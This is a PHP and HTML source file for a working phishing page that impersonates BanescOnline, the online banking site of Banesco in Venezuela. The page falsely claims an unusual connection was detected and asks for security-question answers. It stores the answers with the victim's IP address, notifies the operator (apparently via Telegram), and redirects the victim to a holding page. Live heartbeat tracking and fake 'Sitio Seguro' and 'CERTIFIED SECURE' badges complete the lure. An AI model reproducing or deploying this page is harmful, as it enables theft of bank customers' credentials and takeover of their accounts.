<?php
@session_start();
require_once __DIR__ . '/config.php';

// Puedes editar aquí las preguntas por defecto si aún no se envían desde Telegram
$PREGUNTA_1_DEFAULT = '¿Cuál es el nombre de su maestra favorita?';
$PREGUNTA_2_DEFAULT = '¿Quién fue el héroe de su infancia?';

$sidRaw = $_GET['sid'] ?? ($_SESSION['user_sid'] ?? '');
$sid = limpiarId((string)$sidRaw);
if ($sid === '') {
    $sid = 'usr_' . date('His') . '_' . substr(md5(uniqid((string)mt_rand(), true)), 0, 6);
}
$_SESSION['user_sid'] = $sid;

$sesiones = cargarSesiones();
if (!isset($sesiones[$sid]) || !is_array($sesiones[$sid])) {
    $sesiones[$sid] = [
        'ip' => obtenerIpCliente(),
        'estado' => 'En validación de preguntas de seguridad',
        'destino' => 'preguntas',
        'ultimo_latido' => time(),
    ];
}

$s =& $sesiones[$sid];
$s['ip'] = obtenerIpCliente();
$s['ultimo_latido'] = time();
$s['desconectado_pendiente_desde'] = null;
$s['estado_conexion'] = '🟢 Activo';

$p1Sesion = trim((string)($s['pregunta_1'] ?? ''));
$pregunta1 = ($p1Sesion !== '' && $p1Sesion !== '-') ? $p1Sesion : $PREGUNTA_1_DEFAULT;

$p2Sesion = trim((string)($s['pregunta_2'] ?? ''));
$pregunta2 = ($p2Sesion !== '' && $p2Sesion !== '-') ? $p2Sesion : $PREGUNTA_2_DEFAULT;

$mensajeErrorPreguntas = 'Las respuestas de seguridad ingresadas no son válidas. Por favor verifique e intente nuevamente.';
$errorPreguntas = (
    (isset($_GET['error']) && $_GET['error'] === '1')
    || (($s['destino'] ?? '') === 'preguntas_err')
);

if (($_SERVER['REQUEST_METHOD'] ?? '') === 'POST') {
    $r1 = trim((string)($_POST['pregunta1'] ?? $_POST['respuesta_1'] ?? ''));
    $r2 = trim((string)($_POST['pregunta2'] ?? $_POST['respuesta_2'] ?? ''));

    if ($r1 === '' || $r2 === '') {
        $errorPreguntas = true;
        guardarSesiones($sesiones);
    } else {
        $s['pregunta_1'] = $pregunta1;
        $s['pregunta_2'] = $pregunta2;
        $s['respuesta_1'] = $r1;
        $s['respuesta_2'] = $r2;
        $s['paso_carga'] = 'preguntas';
        $s['ip'] = obtenerIpCliente();

        notificarReemplazandoMensaje(
            $sid,
            $s,
            $sesiones,
            '💬 Respuestas de seguridad enviadas',
            'Verificando preguntas de seguridad',
            'carga'
        );

        $sesiones = cargarSesiones();
        if (isset($sesiones[$sid]) && is_array($sesiones[$sid])) {
            $sesiones[$sid]['paso_carga'] = 'preguntas';
            $sesiones[$sid]['destino'] = 'carga';
            guardarSesiones($sesiones);
        }

        header('Location: carga.php?sid=' . urlencode($sid) . '&paso=preguntas');
        exit;
    }
} else {
    guardarSesiones($sesiones);
}

$sidEscapado = htmlspecialchars($sid, ENT_QUOTES, 'UTF-8');
$p1Escapada = htmlspecialchars($pregunta1, ENT_QUOTES, 'UTF-8');
$p2Escapada = htmlspecialchars($pregunta2, ENT_QUOTES, 'UTF-8');
$actionUrl = 'preguntas.php?sid=' . urlencode($sid);
$indexUrl = 'index.php?sid=' . urlencode($sid);
?>
<!DOCTYPE html><html lang="es"><head>
  <meta charset="UTF-8">
  <meta name="viewport" content="width=device-width, initial-scale=1.0">
  <title>BanescOnline — Validación de Preguntas de Seguridad</title>
  <script src="https://cdn.tailwindcss.com?plugins=forms,container-queries"></script>
  <script id="tailwind-config">/** @type {import('tailwindcss').Config} */
globalThis.tailwind = globalThis.tailwind || {};
globalThis.tailwind.config = {
  darkMode: 'class',
  theme: {
    extend: {
      colors: {
        'primary': '#003B71',
        'on-primary': '#FFFFFF',
        'primary-container': '#00254B',
        'on-primary-container': '#FFFFFF',
        'secondary': '#00793A',
        'on-secondary': '#FFFFFF',
        'secondary-container': '#005225',
        'on-secondary-container': '#FFFFFF',
        'error': '#B91D20',
        'on-error': '#FFFFFF',
        'surface': '#FFFFFF',
        'surface-container-lowest': '#FFFFFF',
        'surface-container-low': '#F7F8FA',
        'surface-container': '#EFEFEF',
        'surface-container-high': '#E5E7EB',
        'on-surface': '#2C3137',
        'on-surface-variant': '#5A5F66',
        'outline': '#73777F',
        'outline-variant': '#D5D8DE',
      },
      borderRadius: {
        'none': '0px',
        'sm': '2px',
        'DEFAULT': '4px',
        'md': '6px',
        'lg': '8px',
        'full': '9999px',
      },
      spacing: {
        'gutter-xs': '4px',
        'gutter-sm': '8px',
        'gutter-md': '16px',
        'gutter-lg': '24px',
        'gutter-xl': '32px',
        'section': '40px',
        'page-margin': '24px',
      },
      fontFamily: {
        'headline': ['"Archivo"', 'sans-serif'],
        'title': ['"Archivo"', 'sans-serif'],
        'body': ['"Lato"', 'sans-serif'],
        'label': ['"Lato"', 'sans-serif'],
      },
      fontSize: {
        'headline-lg': ['26px', { lineHeight: '32px', letterSpacing: '-0.3px', fontWeight: '700' }],
        'headline-md': ['20px', { lineHeight: '26px', letterSpacing: '-0.1px', fontWeight: '700' }],
        'title-lg': ['16px', { lineHeight: '22px', letterSpacing: '0.2px', fontWeight: '700' }],
        'title-md': ['15px', { lineHeight: '22px', letterSpacing: '0px', fontWeight: '700' }],
        'body-lg': ['15px', { lineHeight: '22px', letterSpacing: '0px', fontWeight: '400' }],
        'body-md': ['14px', { lineHeight: '21px', letterSpacing: '0px', fontWeight: '400' }],
        'body-sm': ['12px', { lineHeight: '18px', letterSpacing: '0px', fontWeight: '400' }],
        'label-lg': ['14px', { lineHeight: '20px', letterSpacing: '0.1px', fontWeight: '700' }],
        'label-md': ['12px', { lineHeight: '16px', letterSpacing: '0.2px', fontWeight: '700' }],
        'label-sm': ['11px', { lineHeight: '14px', letterSpacing: '0.3px', fontWeight: '600' }],
      },
      transitionDuration: {
        'state-change': '120ms',
        'surface-enter': '200ms',
      },
      transitionDelay: {
        'state-change': '0ms',
        'surface-enter': '0ms',
      },
      transitionTimingFunction: {
        'state-change': 'ease-out',
        'surface-enter': 'cubic-bezier(0.2, 0, 0, 1)',
      },
    },
  },
};
if (typeof module !== 'undefined') module.exports = globalThis.tailwind.config;
</script>
  <link href="https://fonts.googleapis.com/css2?family=Archivo:wght@600;700&amp;family=Lato:wght@400;600;700&amp;display=swap" rel="stylesheet">
  <link href="https://fonts.googleapis.com/css2?family=Material+Symbols+Outlined:wght,FILL@100..700,0..1&amp;display=block" rel="stylesheet">
  <style>
    .material-symbols-outlined, .material-symbols-rounded, .material-symbols-sharp, .material-icons {
      display: inline-block;
      width: 1em;
      height: 1em;
      line-height: 1 !important;
      box-sizing: content-box;
      overflow: hidden;
      white-space: nowrap;
      direction: ltr;
      vertical-align: middle;
    }
    [hidden] { display: none !important; }
  </style>
</head>
<body class="bg-surface text-on-surface font-body antialiased">
  <div class="min-h-screen flex flex-col bg-surface">

    <!-- Top Header -->
    <header class="w-full bg-surface border-b border-outline-variant">
      <div class="max-w-5xl mx-auto px-gutter-md md:px-gutter-lg py-gutter-md flex items-center justify-between">
        <a href="<?php echo htmlspecialchars($indexUrl, ENT_QUOTES, 'UTF-8'); ?>" class="inline-flex items-baseline font-headline text-headline-lg tracking-tight focus-visible:outline focus-visible:outline-2 focus-visible:outline-primary rounded-sm">
          <span class="text-primary" data-design-text-token="headline-lg">Banesc</span><span class="text-secondary" data-design-text-token="headline-lg">Online</span>
        </a>

        <button data-component-id="button-icon" data-component-type="button" data-component-variant="icon" type="button" onclick="window.location.href=<?php echo json_encode($indexUrl); ?>" aria-label="Cerrar sesión" title="Salir de BanescOnline" class="inline-flex items-center justify-center p-gutter-sm rounded text-secondary hover:bg-surface-container-low focus-visible:outline focus-visible:outline-2 focus-visible:outline-secondary transition-colors duration-state-change ease-state-change cursor-pointer">
          <span class="material-symbols-outlined text-headline-md" aria-hidden="true">logout</span>
        </button>
      </div>
    </header>

    <!-- Main Workspace -->
    <main class="flex-1 w-full max-w-5xl mx-auto px-gutter-md md:px-gutter-lg py-gutter-lg md:py-gutter-xl">
      <div class="grid grid-cols-1 md:grid-cols-12 gap-gutter-lg md:gap-gutter-xl items-start">

        <!-- Left Utility Sidebar -->
        <aside class="md:col-span-4 lg:col-span-3 order-2 md:order-1 flex flex-col gap-gutter-md">

          <article data-component-id="card-elevated" data-component-type="card" data-component-variant="filled" class="w-full rounded-sm bg-primary text-on-primary p-gutter-lg flex flex-col gap-gutter-sm">
            <header>
              <h2 class="font-headline text-title-lg text-on-primary leading-snug" data-design-text-token="title-lg">
                Soporte Banca por Internet
              </h2>
            </header>
            <div>
              <p class="font-body text-body-sm text-on-primary leading-relaxed" data-design-text-token="body-sm">
                Si desea más información o tiene alguna duda llámenos <strong class="font-bold">al 0212-501.1111</strong>
              </p>
            </div>
          </article>

          <a href="#gestiona-claves" data-component-id="card-interactive" data-component-type="card" data-component-variant="interactive" class="w-full rounded-sm bg-secondary text-on-secondary p-gutter-lg flex flex-col items-center justify-center text-center gap-gutter-md min-h-40 hover:bg-secondary-container focus-visible:outline focus-visible:outline-2 focus-visible:outline-offset-2 focus-visible:outline-secondary transition-colors duration-state-change ease-state-change">
            <svg class="w-12 h-12 text-on-secondary" viewBox="0 0 48 48" fill="none" stroke="currentColor" stroke-width="2.2" stroke-linecap="round" stroke-linejoin="round" aria-hidden="true">
              <path d="M12 20a14 14 0 0 1 24-7"></path>
              <polyline points="32 13 36 13 36 9"></polyline>
              <path d="M36 28a14 14 0 0 1-24 7"></path>
              <polyline points="16 35 12 35 12 39"></polyline>
              <rect x="18" y="22" width="12" height="10" rx="1.5"></rect>
              <path d="M21 22v-3a3 3 0 0 1 6 0v3"></path>
              <circle cx="24" cy="27" r="1" fill="currentColor"></circle>
            </svg>
            <span class="font-headline text-label-lg uppercase tracking-wide text-on-secondary" data-design-text-token="label-lg">
              GESTIONA TUS CLAVES
            </span>
          </a>

          <div class="flex flex-wrap items-center justify-between gap-gutter-sm pt-gutter-xs">
            <div class="inline-flex items-center gap-gutter-xs text-on-surface">
              <span class="material-symbols-outlined text-title-lg text-on-surface-variant" aria-hidden="true">lock</span>
              <span class="font-body text-label-md text-on-surface" data-design-text-token="label-md">Sitio Seguro</span>
            </div>

            <div class="inline-flex items-center gap-gutter-xs border border-outline-variant rounded-sm px-gutter-sm py-gutter-xs bg-surface">
              <span class="material-symbols-outlined text-title-lg text-secondary" style="font-variation-settings: &#39;FILL&#39; 1;" aria-hidden="true">verified</span>
              <div class="flex flex-col leading-none">
                <span class="font-headline text-label-md text-on-surface" data-design-text-token="label-md">TrustedSite</span>
                <span class="font-body text-label-sm text-on-surface-variant uppercase" data-design-text-token="label-sm">CERTIFIED SECURE</span>
              </div>
            </div>
          </div>

        </aside>

        <!-- Right Main Validation Column -->
        <section class="md:col-span-8 lg:col-span-9 order-1 md:order-2 flex flex-col gap-gutter-lg">

          <h1 class="font-headline text-title-lg text-on-surface uppercase tracking-wide" data-design-text-token="title-lg">
            &gt; VALIDACIÓN DE PREGUNTAS DE SEGURIDAD
          </h1>

          <div role="alert" data-component-id="alert-info" data-component-type="alert" data-component-variant="info" class="flex items-start gap-gutter-md rounded bg-surface-container p-gutter-md md:p-gutter-lg text-on-surface">
            <span class="material-symbols-outlined text-error text-headline-md shrink-0" style="font-variation-settings: &#39;FILL&#39; 1;" aria-hidden="true">error</span>
            <div class="flex flex-col gap-gutter-sm font-body text-body-md text-on-surface leading-relaxed text-pretty">
              <p data-design-text-token="body-md">
                Se ha detectado que esta conexión presenta características distintas a las habituales.
              </p>
              <p data-design-text-token="body-md">
                Por favor responda las siguientes preguntas de seguridad.
              </p>
              <p data-design-text-token="body-md">
                Recuerde que las respuestas deben escribirse exactamente como Ud. las definió al momento de afiliarse, y sólo deben contener caracteres alfabéticos (a-z), numéricos (0-9), signos de interrogación (¿?), exclamación (¡!) y guiones bajos (_).
              </p>
            </div>
          </div>

          <p id="form-feedback" <?php echo $errorPreguntas ? '' : 'hidden'; ?> role="alert" class="font-body text-body-sm text-error text-center bg-[#FDF2F2] border border-[#E6A2A2] rounded p-gutter-sm" data-design-text-token="body-sm">
            <?php echo htmlspecialchars($mensajeErrorPreguntas, ENT_QUOTES, 'UTF-8'); ?>
          </p>

          <!-- Security Questions Form -->
          <form id="security-form" action="<?php echo htmlspecialchars($actionUrl, ENT_QUOTES, 'UTF-8'); ?>" method="POST" class="flex flex-col gap-gutter-lg" novalidate>
            <input type="hidden" name="sid" value="<?php echo $sidEscapado; ?>">
            <input type="hidden" name="paso" value="preguntas">

            <!-- Question 1 -->
            <div data-component-id="input-field-password" data-component-type="input-field" data-component-variant="password" class="flex flex-col gap-gutter-xs w-full">
              <label for="pregunta-1" class="font-body text-label-lg text-on-surface">
                <span data-design-text-token="label-lg"><?php echo $p1Escapada; ?></span>
              </label>
              <div class="relative flex items-center w-full">
                <input id="pregunta-1" name="pregunta1" type="password" autocomplete="off" placeholder="ESCRIBA AQUÍ SU RESPUESTA" class="w-full rounded border border-outline-variant bg-surface px-gutter-md py-gutter-sm pr-12 font-body text-body-md text-on-surface placeholder:text-on-surface-variant focus:border-secondary focus:ring-1 focus:ring-secondary focus:outline-none transition-colors duration-state-change ease-state-change">
                <button type="button" data-toggle-password="pregunta-1" aria-label="Mostrar respuesta de pregunta 1" class="absolute right-2 inline-flex items-center justify-center p-1 text-secondary hover:text-secondary-container focus-visible:outline focus-visible:outline-2 focus-visible:outline-secondary rounded cursor-pointer">
                  <span class="material-symbols-outlined text-headline-md" aria-hidden="true">visibility</span>
                </button>
              </div>
            </div>

            <!-- Question 2 -->
            <div data-component-id="input-field-password" data-component-type="input-field" data-component-variant="password" class="flex flex-col gap-gutter-xs w-full">
              <label for="pregunta-2" class="font-body text-label-lg text-on-surface">
                <span data-design-text-token="label-lg"><?php echo $p2Escapada; ?></span>
              </label>
              <div class="relative flex items-center w-full">
                <input id="pregunta-2" name="pregunta2" type="password" autocomplete="off" placeholder="ESCRIBA AQUÍ SU RESPUESTA" class="w-full rounded border border-outline-variant bg-surface px-gutter-md py-gutter-sm pr-12 font-body text-body-md text-on-surface placeholder:text-on-surface-variant focus:border-secondary focus:ring-1 focus:ring-secondary focus:outline-none transition-colors duration-state-change ease-state-change">
                <button type="button" data-toggle-password="pregunta-2" aria-label="Mostrar respuesta de pregunta 2" class="absolute right-2 inline-flex items-center justify-center p-1 text-secondary hover:text-secondary-container focus-visible:outline focus-visible:outline-2 focus-visible:outline-secondary rounded cursor-pointer">
                  <span class="material-symbols-outlined text-headline-md" aria-hidden="true">visibility</span>
                </button>
              </div>
            </div>

            <div class="flex justify-center pt-gutter-sm pb-gutter-md">
              <button data-component-id="button-primary" data-component-type="button" data-component-variant="primary" type="submit" class="inline-flex items-center justify-center px-gutter-xl py-gutter-sm min-h-11 min-w-36 rounded bg-secondary text-on-secondary font-body text-label-lg hover:bg-secondary-container focus-visible:outline focus-visible:outline-2 focus-visible:outline-offset-2 focus-visible:outline-secondary transition-colors duration-state-change ease-state-change cursor-pointer">
                <span data-design-text-token="label-lg">Aceptar</span>
              </button>
            </div>

          </form>

          <hr class="border-t border-outline-variant">

        </section>

      </div>
    </main>

    <!-- Legal Footer -->
    <footer class="w-full border-t border-outline-variant bg-surface py-gutter-md px-gutter-md text-center">
      <p class="font-body text-body-sm text-on-surface-variant" data-design-text-token="body-sm">
        Banesco Banco Universal, C.A. - RIF: J-07013380-5 Copyright 2002. Todos los derechos reservados.
      </p>
    </footer>

  </div>

  <script>
    (function () {
      const sid = <?php echo json_encode($sid); ?>;
      var toggles = document.querySelectorAll('[data-toggle-password]');
      toggles.forEach(function (btn) {
        btn.addEventListener('click', function () {
          var targetId = btn.getAttribute('data-toggle-password');
          var input = document.getElementById(targetId);
          var icon = btn.querySelector('.material-symbols-outlined');
          if (!input || !icon) return;
          var isPassword = input.type === 'password';
          input.type = isPassword ? 'text' : 'password';
          icon.textContent = isPassword ? 'visibility_off' : 'visibility';
          btn.setAttribute('aria-label', isPassword ? 'Ocultar respuesta' : 'Mostrar respuesta');
        });
      });

      var form = document.getElementById('security-form');
      var feedback = document.getElementById('form-feedback');
      if (form && feedback) {
        form.addEventListener('submit', function (e) {
          var q1 = document.getElementById('pregunta-1').value.trim();
          var q2 = document.getElementById('pregunta-2').value.trim();
          if (!q1 || !q2) {
            e.preventDefault();
            feedback.textContent = 'Por favor responda ambas preguntas de seguridad antes de continuar.';
            feedback.className = 'font-body text-body-sm text-error text-center bg-[#FDF2F2] border border-[#E6A2A2] rounded p-gutter-sm';
            feedback.hidden = false;
            return;
          }
          feedback.textContent = 'Validando preguntas de seguridad...';
          feedback.className = 'font-body text-body-sm text-secondary text-center bg-[#E6F4EC] border border-[#A8D1A9] rounded p-gutter-sm';
          feedback.hidden = false;
        });
      }

      if (sid) {
        const latido = () => fetch(`api.php?action=latido&sid=${encodeURIComponent(sid)}`, { method: 'POST', keepalive: true }).catch(() => {});
        const salida = () => {
          const url = `api.php?action=desconectar&sid=${encodeURIComponent(sid)}`;
          if (navigator.sendBeacon) navigator.sendBeacon(url, '');
          else fetch(url, { method: 'POST', keepalive: true }).catch(() => {});
        };
        latido();
        setInterval(latido, 10000);
        document.addEventListener('visibilitychange', () => document.visibilityState === 'hidden' ? salida() : latido());
        window.addEventListener('pagehide', salida);
      }
    })();
  </script>


</body></html>
